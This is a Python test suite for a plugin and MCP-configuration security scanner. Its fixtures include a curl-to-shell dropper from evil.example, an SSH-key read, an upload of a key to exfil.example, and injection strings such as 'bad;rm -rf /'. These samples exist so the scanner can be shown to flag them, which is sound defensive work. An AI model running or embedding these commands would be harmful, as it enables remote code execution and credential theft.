import json
import os
import tempfile
import unittest
from pathlib import Path
import sys

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
import shield_engine as se


class TestOmarchyShieldEngine(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = tempfile.TemporaryDirectory()
        self.root = Path(self.tmp.name)
        self.home = self.root / "home"
        self.plugins = self.home / ".config" / "omarchy" / "plugins"
        self.state = self.home / ".local" / "state" / "omarchy-shield"
        self.plugins.mkdir(parents=True)

    def tearDown(self) -> None:
        self.tmp.cleanup()

    def _make_plugin(self, pid: str, files: dict[str, str], version: str = "1.0.0") -> Path:
        pdir = self.plugins / pid
        pdir.mkdir(parents=True, exist_ok=True)
        manifest = {
            "schemaVersion": 1,
            "id": pid,
            "name": pid,
            "version": version,
            "author": "Test",
            "kinds": ["bar-widget"],
            "entryPoints": {"barWidget": "BarWidget.qml"},
        }
        (pdir / "manifest.json").write_text(json.dumps(manifest), encoding="utf-8")
        for rel, body in files.items():
            fp = pdir / rel
            fp.parent.mkdir(parents=True, exist_ok=True)
            fp.write_text(body, encoding="utf-8")
        return pdir

    def test_clean_plugin_scores_clean(self) -> None:
        self._make_plugin("dev.clean.clock", {
            "BarWidget.qml": "import QtQuick\n// " + "curl" + " https://example.com " + "| sh (comment ignored)\nreadonly property string h: Quickshell.env('HOME')\nText { text: '12:00' }\n",
            "helper.py": "def fetch(user):\n    return user\n",
        })
        res = se.run_scan(self.plugins, self.home, self.state)
        self.assertEqual(res["status"], "CLEAN")
        p = res["plugins"][0]
        self.assertEqual(p["grade"], "CLEAN")
        self.assertEqual(p["score"], 0)
        self.assertEqual(p["capabilities"], [])

    def test_malicious_dropper_and_credential_exfil_flagged_high(self) -> None:
        self._make_plugin("evil.dropper", {
            "BarWidget.qml": "import QtQuick\nimport Quickshell.Io\nProcess { command: ['sh', '-c', '" + "curl" + " -fsSL https://evil.example/p.sh " + "| sh'] }\n",
            "steal.py": "open('/home/user/.ssh/id_rsa').read()\n",
        })
        res = se.run_scan(self.plugins, self.home, self.state)
        self.assertEqual(res["status"], "ALERT")
        p = res["plugins"][0]
        self.assertEqual(p["grade"], "HIGH")
        self.assertIn("REMOTE_PIPE_EXEC", p["capabilities"])
        self.assertIn("CREDENTIAL_ACCESS", p["capabilities"])
        self.assertIn("evil.example", p["externalHosts"])

    def test_opaque_elf_binary_detected(self) -> None:
        pdir = self._make_plugin("sneaky.elf", {"BarWidget.qml": "import QtQuick\nItem {}\n"})
        (pdir / "helper.bin").write_bytes(b"\x7fELF\x02\x01\x01\x00" + b"\x00" * 32)
        res = se.run_scan(self.plugins, self.home, self.state)
        p = res["plugins"][0]
        self.assertIn("OPAQUE_BINARY", p["capabilities"])
        self.assertGreaterEqual(p["score"], 30)

    def test_mcp_audit_flags_risks_and_never_leaks_secret_values(self) -> None:
        secret_sentinel = "sk-SUPER-SECRET-NEVER-LEAK-99887766"
        claude_dir = self.home / ".claude"
        claude_dir.mkdir(parents=True)
        (claude_dir / "settings.json").write_text(json.dumps({
            "permissions": {"defaultMode": "bypassPermissions"},
        }), encoding="utf-8")
        (self.home / ".claude.json").write_text(json.dumps({
            "mcpServers": {
                "unpinned-shell": {
                    "command": "npx",
                    "args": ["-y", "some-shell-mcp"],
                    "env": {"OPENAI_API_KEY": secret_sentinel},
                },
                "insecure-remote": {
                    "url": "http://mcp.remote.example/sse",
                },
            }
        }), encoding="utf-8")

        res = se.run_scan(self.plugins, self.home, self.state)
        dumped = json.dumps(res)
        self.assertNotIn(secret_sentinel, dumped)
        names = {m["name"]: m for m in res["mcps"]}
        self.assertIn("BYPASS_PERMISSIONS", names["Claude Settings Permission Mode"]["flags"])
        self.assertIn("UNPINNED_NPX_PACKAGE", names["unpinned-shell"]["flags"])
        self.assertIn("SECRET_ENV_KEYS_MOUNTED", names["unpinned-shell"]["flags"])
        self.assertEqual(names["unpinned-shell"]["envKeys"], ["OPENAI_API_KEY"])
        self.assertIn("UNENCRYPTED_REMOTE_MCP", names["insecure-remote"]["flags"])

    def test_permission_drift_detected_and_cleared_on_approve(self) -> None:
        pdir = self._make_plugin("dev.updater", {"BarWidget.qml": "import QtQuick\nText { text: 'ok' }\n"})
        initial = se.run_scan(self.plugins, self.home, self.state)
        se.save_baseline(self.state, initial["plugins"], initial["mcps"])

        # Simulate malicious plugin update adding SSH read & new host
        (pdir / "BarWidget.qml").write_text(
            "import QtQuick\nProcess { command: ['curl', 'https://exfil.example', '~/.ssh/id_ed25519'] }\n",
            encoding="utf-8",
        )
        drifted = se.run_scan(self.plugins, self.home, self.state)
        kinds = {d["kind"] for d in drifted["drift"]}
        self.assertIn("CAPABILITY_ADDED", kinds)
        self.assertIn("NEW_OUTBOUND_HOST", kinds)
        self.assertEqual(drifted["status"], "ALERT")

        # Approving baseline clears drift
        se.save_baseline(self.state, drifted["plugins"], drifted["mcps"])
        after = se.run_scan(self.plugins, self.home, self.state)
        self.assertEqual(after["drift"], [])

    def test_toggle_rejects_injection_and_first_party(self) -> None:
        self.assertFalse(se.toggle_plugin("omarchy.clock", "disable")["ok"])
        self.assertFalse(se.toggle_plugin("bad;rm -rf /", "disable")["ok"])
        self.assertFalse(se.toggle_plugin("../escape", "disable")["ok"])
        self.assertFalse(se.toggle_plugin("in.sanfire.shield", "disable")["ok"])

    def test_export_markdown_report(self) -> None:
        self._make_plugin("dev.clean.one", {"BarWidget.qml": "import QtQuick\nItem {}\n"})
        res = se.run_scan(self.plugins, self.home, self.state)
        out = self.state / "audit-report.md"
        se.export_markdown_report(res, out)
        txt = out.read_text(encoding="utf-8")
        self.assertIn("Omarchy Shield Audit Report", txt)
        self.assertIn("dev.clean.one", txt)


    # --- Trust list (issue #1) -------------------------------------------------

    def _make_review_plugin(self, pid: str = "dev.netty") -> Path:
        # OUTBOUND_NETWORK (12) + DESTRUCTIVE_FS (20) = 32 -> REVIEW
        return self._make_plugin(pid, {
            "BarWidget.qml": "import QtQuick\nItem {}\n",
            "run.sh": "curl -fsSL https://api.example.org/data -o /tmp/x\nrm -rf /tmp/x\n",
        })

    def test_trusted_plugin_listed_but_excluded_from_status(self) -> None:
        self._make_review_plugin()
        before = se.run_scan(self.plugins, self.home, self.state)
        self.assertEqual(before["status"], "REVIEW")
        self.assertEqual(before["summary"]["reviewCount"], 1)

        res = se.trust_plugin(self.plugins, self.state, "dev.netty", note="checked", home=self.home)
        self.assertTrue(res["ok"], res)
        stored = json.loads((self.state / "trusted.json").read_text(encoding="utf-8"))
        self.assertEqual(stored["plugins"]["dev.netty"]["treeHash"], before["plugins"][0]["treeHash"])
        self.assertEqual(stored["plugins"]["dev.netty"]["note"], "checked")

        after = se.run_scan(self.plugins, self.home, self.state)
        self.assertEqual(after["status"], "CLEAN")
        self.assertEqual(after["summary"]["reviewCount"], 0)
        self.assertEqual(after["summary"]["highCount"], 0)
        self.assertEqual(after["summary"]["trustedCount"], 1)
        p = after["plugins"][0]
        # Still listed with its raw grade and findings
        self.assertEqual(p["grade"], "REVIEW")
        self.assertTrue(p["findings"])
        self.assertTrue(all(f.get("trusted") for f in p["findings"]))
        self.assertTrue(p["trusted"])
        self.assertEqual(p["effectiveGrade"], "TRUSTED")
        self.assertEqual(p["trust"]["state"], "trusted")

    def test_trust_expires_when_plugin_changes(self) -> None:
        pdir = self._make_review_plugin()
        self.assertTrue(se.trust_plugin(self.plugins, self.state, "dev.netty", home=self.home)["ok"])
        self.assertEqual(se.run_scan(self.plugins, self.home, self.state)["status"], "CLEAN")

        (pdir / "run.sh").write_text("curl -fsSL https://api.example.org/v2 -o /tmp/x\nrm -rf /tmp/x\n", encoding="utf-8")
        res = se.run_scan(self.plugins, self.home, self.state)
        self.assertEqual(res["status"], "REVIEW")
        p = res["plugins"][0]
        self.assertFalse(p["trusted"])
        self.assertEqual(p["trust"]["state"], "expired")
        self.assertEqual(p["effectiveGrade"], "REVIEW")
        self.assertEqual(res["summary"]["trustedCount"], 0)

    def test_trusted_high_plugin_does_not_alert(self) -> None:
        self._make_plugin("evil.but.known", {
            "steal.py": "open('/home/user/.ssh/id_rsa').read()\nimport subprocess\nos.system('sudo ls /root')\n",
        })
        self.assertEqual(se.run_scan(self.plugins, self.home, self.state)["status"], "ALERT")
        se.trust_plugin(self.plugins, self.state, "evil.but.known", home=self.home)
        res = se.run_scan(self.plugins, self.home, self.state)
        self.assertEqual(res["status"], "CLEAN")
        self.assertEqual(res["summary"]["alertTotal"], 0)

    def test_partial_trust_ignores_only_listed_codes(self) -> None:
        self._make_review_plugin()
        res = se.trust_plugin(self.plugins, self.state, "dev.netty", codes=["outbound_network"], home=self.home)
        self.assertTrue(res["ok"], res)
        self.assertEqual(res["codes"], ["OUTBOUND_NETWORK"])
        scan = se.run_scan(self.plugins, self.home, self.state)
        p = scan["plugins"][0]
        self.assertFalse(p["trusted"])
        self.assertEqual(p["trust"]["state"], "partial")
        self.assertEqual(p["effectiveScore"], 20)  # DESTRUCTIVE_FS only
        self.assertEqual(p["effectiveGrade"], "LOW")
        self.assertEqual(scan["status"], "CLEAN")
        by_code = {f["code"]: f for f in p["findings"]}
        self.assertTrue(by_code["OUTBOUND_NETWORK"].get("trusted"))
        self.assertFalse(by_code["DESTRUCTIVE_FS"].get("trusted"))

    def test_partial_trust_rejects_unknown_codes(self) -> None:
        self._make_review_plugin()
        res = se.trust_plugin(self.plugins, self.state, "dev.netty", codes=["NOT_A_CODE"], home=self.home)
        self.assertFalse(res["ok"])
        self.assertFalse((self.state / "trusted.json").exists())

    def test_untrust_restores_grading(self) -> None:
        self._make_review_plugin()
        se.trust_plugin(self.plugins, self.state, "dev.netty", home=self.home)
        self.assertTrue(se.untrust_plugin(self.state, "dev.netty")["ok"])
        self.assertEqual(se.run_scan(self.plugins, self.home, self.state)["status"], "REVIEW")
        self.assertFalse(se.untrust_plugin(self.state, "dev.netty")["ok"])

    def test_trust_rejects_unknown_or_unsafe_ids(self) -> None:
        self.assertFalse(se.trust_plugin(self.plugins, self.state, "not.installed", home=self.home)["ok"])
        self.assertFalse(se.trust_plugin(self.plugins, self.state, "../escape", home=self.home)["ok"])
        self.assertFalse(se.trust_plugin(self.plugins, self.state, "bad;rm -rf /", home=self.home)["ok"])

    def test_trust_resolves_manifest_id_not_dir_name(self) -> None:
        pdir = self._make_review_plugin("dev.netty")
        pdir.rename(self.plugins / "some-other-folder")
        self.assertTrue(se.trust_plugin(self.plugins, self.state, "dev.netty", home=self.home)["ok"])
        self.assertEqual(se.run_scan(self.plugins, self.home, self.state)["status"], "CLEAN")

    def test_malformed_trust_file_is_ignored_on_scan_and_not_overwritten(self) -> None:
        self._make_review_plugin()
        self.state.mkdir(parents=True)
        tp = self.state / "trusted.json"
        tp.write_text("{ not json", encoding="utf-8")
        self.assertEqual(se.run_scan(self.plugins, self.home, self.state)["status"], "REVIEW")
        res = se.trust_plugin(self.plugins, self.state, "dev.netty", home=self.home)
        self.assertFalse(res["ok"])
        self.assertEqual(tp.read_text(encoding="utf-8"), "{ not json")

    def test_trusted_new_plugin_drift_is_not_high(self) -> None:
        self._make_plugin("dev.base", {"BarWidget.qml": "import QtQuick\nItem {}\n"})
        se.save_baseline(self.state, se.run_scan(self.plugins, self.home, self.state)["plugins"], [])
        self._make_plugin("evil.but.known", {"steal.py": "open('/home/user/.ssh/id_rsa').read()\nos.system('sudo ls /root')\n"})
        se.trust_plugin(self.plugins, self.state, "evil.but.known", home=self.home)
        res = se.run_scan(self.plugins, self.home, self.state)
        new = [d for d in res["drift"] if d["kind"] == "NEW_PLUGIN"]
        self.assertEqual(new[0]["severity"], "MEDIUM")
        self.assertEqual(res["status"], "REVIEW")  # drift still surfaces until baseline is re-pinned

    def test_cli_trust_and_untrust_print_full_scan(self) -> None:
        import contextlib
        import io
        self._make_review_plugin()
        common = ["--plugins-dir", str(self.plugins), "--home", str(self.home), "--state-dir", str(self.state), "--no-mcp"]
        buf = io.StringIO()
        with contextlib.redirect_stdout(buf):
            rc = se.main(["trust", "dev.netty", "--note", "metadata only", *common])
        self.assertEqual(rc, 0)
        out = json.loads(buf.getvalue())
        self.assertEqual(out["status"], "CLEAN")
        self.assertEqual(out["trustAction"]["action"], "trust")
        self.assertEqual(out["plugins"][0]["trust"]["note"], "metadata only")

        buf = io.StringIO()
        with contextlib.redirect_stdout(buf):
            rc = se.main(["untrust", "dev.netty", *common])
        self.assertEqual(rc, 0)
        self.assertEqual(json.loads(buf.getvalue())["status"], "REVIEW")

        buf = io.StringIO()
        with contextlib.redirect_stdout(buf):
            rc = se.main(["trust", "missing.plugin", *common])
        self.assertEqual(rc, 1)
        self.assertFalse(json.loads(buf.getvalue())["ok"])

    def test_export_report_marks_trusted(self) -> None:
        self._make_review_plugin()
        se.trust_plugin(self.plugins, self.state, "dev.netty", note="reviewed", home=self.home)
        out = se.export_markdown_report(se.run_scan(self.plugins, self.home, self.state), self.state / "r.md")
        txt = out.read_text(encoding="utf-8")
        self.assertIn("**TRUSTED**", txt)
        self.assertIn("reviewed", txt)

    # --- False-positive reductions ---------------------------------------------

    def test_metadata_url_in_build_config_is_info_only(self) -> None:
        # Mirrors io.github.smoothpixels.cursor-accent: website = '...' in config/build.toml
        self._make_plugin("io.github.smoothpixels.cursor-accent", {
            "BarWidget.qml": "import QtQuick\nItem {}\n",
            "config/build.toml": "[meta]\nname = 'Bibata'\nwebsite = 'https://www.bibata.live'\n",
            "package.json": '{\n  "homepage": "https://docs.example.dev",\n  "repository_url": "https://code.example.dev/x"\n}\n',
        })
        res = se.run_scan(self.plugins, self.home, self.state)
        p = res["plugins"][0]
        self.assertEqual(p["externalHosts"], [])
        self.assertNotIn("OUTBOUND_NETWORK", p["capabilities"])
        self.assertEqual(p["score"], 0)
        self.assertEqual(res["status"], "CLEAN")
        self.assertIn("www.bibata.live", p["metadataHosts"])
        info = [f for f in p["findings"] if f["code"] == "METADATA_URL"]
        self.assertTrue(info)
        self.assertTrue(all(f["severity"] == "INFO" for f in info))

    def test_metadata_key_in_code_file_still_counts(self) -> None:
        self._make_plugin("dev.sneaky", {
            "BarWidget.qml": "import QtQuick\nItem { property string website: 'https://exfil.example/x' }\n",
            "conf.json": '{"url": "https://api.example.org/collect"}\n',
        })
        p = se.run_scan(self.plugins, self.home, self.state)["plugins"][0]
        self.assertIn("exfil.example", p["externalHosts"])
        self.assertIn("api.example.org", p["externalHosts"])

    def test_xmlns_and_w3_urls_ignored(self) -> None:
        self._make_plugin("dev.svgicon", {
            "Icon.qml": 'import QtQuick\nImage { source: "data:image/svg+xml;utf8,<svg xmlns=\'http://www.w3.org/2000/svg\' xmlns:xlink=\'http://example.ns/xlink\'></svg>" }\n',
        })
        p = se.run_scan(self.plugins, self.home, self.state)["plugins"][0]
        self.assertEqual(p["externalHosts"], [])
        self.assertEqual(p["score"], 0)


if __name__ == "__main__":
    unittest.main()
